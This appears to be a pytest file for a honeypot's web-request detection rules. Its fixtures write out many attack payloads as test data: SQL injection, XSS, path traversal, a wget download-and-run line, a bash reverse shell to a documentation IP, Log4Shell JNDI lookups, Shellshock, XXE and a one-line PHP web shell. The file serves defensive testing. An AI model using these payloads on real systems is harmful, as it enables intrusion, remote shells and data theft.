import pytest

from honeypot.deception.web.detection import (
    MAX_FINDINGS,
    RequestView,
    build_segments,
    classify_upload,
    decode_component,
    detect,
    detect_enumeration,
    identify_tools,
    iter_rules,
)


def view(
    target: str = "/",
    *,
    method: str = "GET",
    headers: tuple[tuple[str, str], ...] = (),
    body: bytes = b"",
    content_type: str = "",
) -> RequestView:
    path, _, query = target.partition("?")
    return RequestView(
        method=method,
        target=target,
        path=path,
        query=query,
        headers=headers,
        body=body,
        content_type=content_type,
    )


def rule_ids(request: RequestView) -> set[str]:
    return {finding.rule_id for finding in detect(request)}


def test_rule_ids_are_unique() -> None:
    ids = [rule_id for rule_id, _, _ in iter_rules()]
    assert len(ids) == len(set(ids))
    assert {"jndi-lookup", "deser-java-binary", "upload-script-content"} <= set(ids)


@pytest.mark.parametrize(
    ("target", "expected"),
    [
        ("/item?id=1%20UNION%20ALL%20SELECT%20null,version()--", "sqli-union-select"),
        ("/item?id=1/**/union/**/select/**/1", "sqli-union-select"),
        ("/login?user=admin%27%20OR%20%271%27%3D%271", "sqli-quoted-tautology"),
        ("/item?id=1%20or%201=1", "sqli-numeric-tautology"),
        ("/item?id=1%27--%20", "sqli-comment-terminator"),
        ("/item?id=1%20AND%20SLEEP(5)", "sqli-time-delay"),
        ("/item?id=1;WAITFOR%20DELAY%20%270:0:5%27", "sqli-time-delay"),
        ("/item?q=select%20*%20from%20information_schema.tables", "sqli-schema-probe"),
        ("/item?id=1;%20DROP%20TABLE%20users", "sqli-stacked-query"),
        ("/item?id=extractvalue(1,concat(0x7e,version()))", "sqli-error-based"),
        ("/item?id=1;exec%20xp_cmdshell%20%27dir%27", "sqli-file-or-command"),
        ("/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "xss-script-tag"),
        ("/search?q=%3Cimg%20src=x%20onerror=alert(1)%3E", "xss-event-handler"),
        ("/search?q=%3Csvg/onload=confirm(1)%3E", "xss-event-handler"),
        ("/go?url=javascript:alert(document.domain)", "xss-script-uri"),
        ("/search?q=%3Ciframe%20src=//evil%3E", "xss-embedded-content"),
        ("/search?q=prompt(1)", "xss-script-sink"),
        ("/download?file=../../../etc/passwd", "traversal-dot-segment"),
        ("/download?file=..%2F..%2Fsecret", "traversal-encoded"),
        ("/static/%2e%2e/%2e%2e/app.py", "traversal-encoded"),
        ("/cgi-bin/%c0%ae%c0%ae/x", "traversal-encoded"),
        ("/index.php?page=/etc/passwd", "lfi-unix-file"),
        ("/index.php?page=/proc/self/environ", "lfi-unix-file"),
        ("/view?f=C:%5CWindows%5Cwin.ini", "lfi-windows-file"),
        ("/index.php?page=php://filter/convert.base64-encode/resource=index", "lfi-stream-wrapper"),
        ("/index.php?page=http://203.0.113.5/shell.txt?", "rfi-remote-script"),
        ("/fetch?url=http://169.254.169.254/latest/meta-data/", "ssrf-cloud-metadata"),
        ("/fetch?url=http://127.0.0.1:8080/admin", "ssrf-internal-url"),
        ("/fetch?url=gopher://127.0.0.1:6379/_INFO", "ssrf-uncommon-scheme"),
        ("/ping?host=127.0.0.1;id", "cmdi-chained-command"),
        ("/ping?host=x%7C%7Ccat%20/etc/hosts", "cmdi-chained-command"),
        ("/ping?host=$(whoami)", "cmdi-chained-command"),
        ("/x?c=cd%20/tmp;wget%20http://198.51.100.1/x.sh", "cmdi-download-execute"),
        (
            "/x?c=bash%20-i%20%3E%26%20/dev/tcp/198.51.100.1/4444%200%3E%261",
            "cmdi-download-execute",
        ),
        ("/page?name={{7*7}}", "ssti-arithmetic-probe"),
        ("/page?name={{''.__class__.__mro__}}", "ssti-object-traversal"),
        ("/index.action?x=%25%7B(%23_memberAccess)%7D", "expression-ognl"),
        ("/x?class.module.classLoader.URLs[0]=0", "expression-spring"),
        ("/x?d=Tzo4OiJzdGRDbGFzcyI6MDp7fQ&o=O:8:%22stdClass%22:0:{}", "deser-php-object"),
        ("/x?token=rO0ABXNyABFqYXZh", "deser-java-object"),
        ("/manager..;/html", "authbypass-path-parameter"),
    ],
)
def test_attack_patterns_are_detected(target: str, expected: str) -> None:
    assert expected in rule_ids(view(target))


@pytest.mark.parametrize(
    "target",
    [
        "/",
        "/index.html",
        "/blog/2-ways-to-or-not?page=2&sort=asc&id=5",
        "/search?q=rock+and+roll",
        "/search?q=O%27Brien",
        "/catalog?category=cats%20%26%20dogs",
        "/api/v1/items?limit=10&offset=20",
        "/wp-content/themes/style.css?ver=1.0",
        "/products?id=42&ref=home",
    ],
)
def test_benign_requests_produce_no_findings(target: str) -> None:
    benign_headers = (
        ("Host", "example.org"),
        ("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0"),
        ("Accept", "text/html,application/xhtml+xml;q=0.9,*/*;q=0.8"),
        ("Accept-Language", "en-US,en;q=0.5"),
        ("Cookie", "id=5; session=abc123; theme=dark"),
        ("Referer", "https://example.org/list?page=2&id=7"),
    )
    assert detect(view(target, headers=benign_headers)) == []


def test_benign_json_body_produces_no_findings() -> None:
    body = b'{"color": "#ffffff", "title": "Q3 report; draft", "items": [1, 2, 3]}'
    assert detect(view("/api", method="POST", body=body, content_type="application/json")) == []


def test_form_body_parameters_are_inspected() -> None:
    body = b"username=admin%27+or+%27a%27%3D%27a&password=x"
    findings = detect(
        view("/login", method="POST", body=body, content_type="application/x-www-form-urlencoded")
    )
    assert {(f.rule_id, f.location) for f in findings} == {("sqli-quoted-tautology", "form")}


def test_header_attacks_are_located() -> None:
    findings = detect(
        view(
            "/cgi-bin/status",
            headers=(("User-Agent", "() { :; }; /bin/bash -c 'id'"),),
        )
    )
    locations = {(f.rule_id, f.location) for f in findings}
    assert ("cmdi-shellshock", "header:User-Agent") in locations
    assert ("cmdi-download-execute", "header:User-Agent") in locations


@pytest.mark.parametrize(
    "payload",
    [
        "${jndi:ldap://198.51.100.1/a}",
        "${${lower:j}ndi:ldap://198.51.100.1/a}",
        "${${::-j}${::-n}${::-d}${::-i}:rmi://198.51.100.1/a}",
        "${${env:NOPE:-j}ndi${env:NOPE:-:}ldap://x/a}",
        "${${upper:j}${lower:n}di:dns://x}",
    ],
)
def test_jndi_lookups_and_obfuscations(payload: str) -> None:
    findings = detect(view("/", headers=(("X-Api-Version", payload),)))
    assert [(f.rule_id, f.category) for f in findings] == [("jndi-lookup", "jndi_injection")]


def test_header_based_bypass_attempts() -> None:
    ids = rule_ids(
        view("/", headers=(("X-Original-URL", "/admin"), ("X-Forwarded-For", "127.0.0.1")))
    )
    assert {"authbypass-url-override-header", "authbypass-spoofed-client-ip"} <= ids
    assert "authbypass-spoofed-client-ip" not in rule_ids(
        view("/", headers=(("X-Forwarded-For", "198.51.100.1"),))
    )


def test_xxe_and_binary_deserialization_in_body() -> None:
    xxe = b'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'
    assert "xxe-external-entity" in rule_ids(
        view("/api", method="POST", body=xxe, content_type="application/xml")
    )
    java = b"\xac\xed\x00\x05sr\x00\x11java.util.HashMap"
    assert "deser-java-binary" in rule_ids(view("/invoker", method="POST", body=java))


def test_findings_record_evidence_and_are_deduplicated() -> None:
    findings = detect(view("/x?a=%3Cscript%3E&b=%3Cscript%3E"))
    scripts = [f for f in findings if f.rule_id == "xss-script-tag"]
    assert len(scripts) == 1
    assert "<script>" in scripts[0].evidence
    assert scripts[0].confidence == "high"


def test_findings_are_capped() -> None:
    query = "&".join(f"p{index}=%3Cscript%3E" for index in range(100))
    findings = detect(view(f"/x?{query}"))
    assert len(findings) <= MAX_FINDINGS


def test_decode_component_handles_double_encoding() -> None:
    assert decode_component("%252e%252e%252f") == "../"
    assert decode_component("a+b", plus_as_space=True) == "a b"
    assert decode_component("a+b") == "a+b"


def test_cookie_values_are_split_into_segments() -> None:
    segments = build_segments(view("/", headers=(("Cookie", "a=1; b=%3Cscript%3E"),)))
    cookie_texts = [s.text for s in segments if s.name == "Cookie"]
    assert cookie_texts == ["a=1", "b=<script>"]


@pytest.mark.parametrize(
    ("path", "rule_id"),
    [
        ("/.env", "enum-secrets-file"),
        ("/app/.env.production", "enum-secrets-file"),
        ("/.aws/credentials", "enum-secrets-file"),
        ("/wp-config.php.bak", "enum-secrets-file"),
        ("/.git/config", "enum-source-control"),
        ("/backup.sql", "enum-backup-file"),
        ("/site.tar.gz", "enum-backup-file"),
        ("/phpinfo.php", "enum-diagnostics"),
        ("/actuator/env", "enum-diagnostics"),
        ("/phpmyadmin/index.php", "enum-admin-interface"),
        ("/manager/html", "enum-admin-interface"),
        ("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "enum-vulnerable-endpoint"),
        ("/cgi-bin/luci", "enum-vulnerable-endpoint"),
        ("/remote/fgt_lang", "enum-vulnerable-endpoint"),
        ("/%2Egit/HEAD", "enum-source-control"),
    ],
)
def test_enumeration_rules(path: str, rule_id: str) -> None:
    assert rule_id in {finding.rule_id for finding in detect_enumeration(path)}


@pytest.mark.parametrize("path", ["/", "/index.php", "/about/", "/environment", "/github"])
def test_ordinary_paths_are_not_enumeration(path: str) -> None:
    assert detect_enumeration(path) == []


@pytest.mark.parametrize(
    ("user_agent", "tags"),
    [
        ("sqlmap/1.7.2#stable (https://sqlmap.org)", ["tool:sqlmap"]),
        (
            "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
            ["tool:nmap"],
        ),
        ("curl/8.5.0", ["tool:curl"]),
        ("Mozilla/5.0 zgrab/0.x", ["tool:zgrab"]),
        ("Mozilla/5.0 (Windows NT 10.0; Win64; x64)", []),
        (None, ["user-agent:missing"]),
        ("", ["user-agent:missing"]),
    ],
)
def test_tool_identification(user_agent: str | None, tags: list[str]) -> None:
    assert identify_tools(user_agent) == tags


@pytest.mark.parametrize(
    ("filename", "content", "expected"),
    [
        ("shell.php", b"GIF89a", {"upload-executable-extension"}),
        ("avatar.php.jpg", b"\xff\xd8\xff", {"upload-double-extension"}),
        (".htaccess", b"AddType application/x-httpd-php .jpg", {"upload-server-config"}),
        ("image.jpg", b"GIF89a<?php system($_GET['c']); ?>", {"upload-script-content"}),
        (
            "C:\\temp\\cmd.aspx",
            b'<%@ Page Language="C#" %>',
            {"upload-executable-extension", "upload-script-content"},
        ),
        ("report.pdf", b"%PDF-1.7", set()),
        (None, b"plain data", set()),
    ],
)
def test_upload_classification(filename: str | None, content: bytes, expected: set[str]) -> None:
    assert {f.rule_id for f in classify_upload(filename, content, "body")} == expected
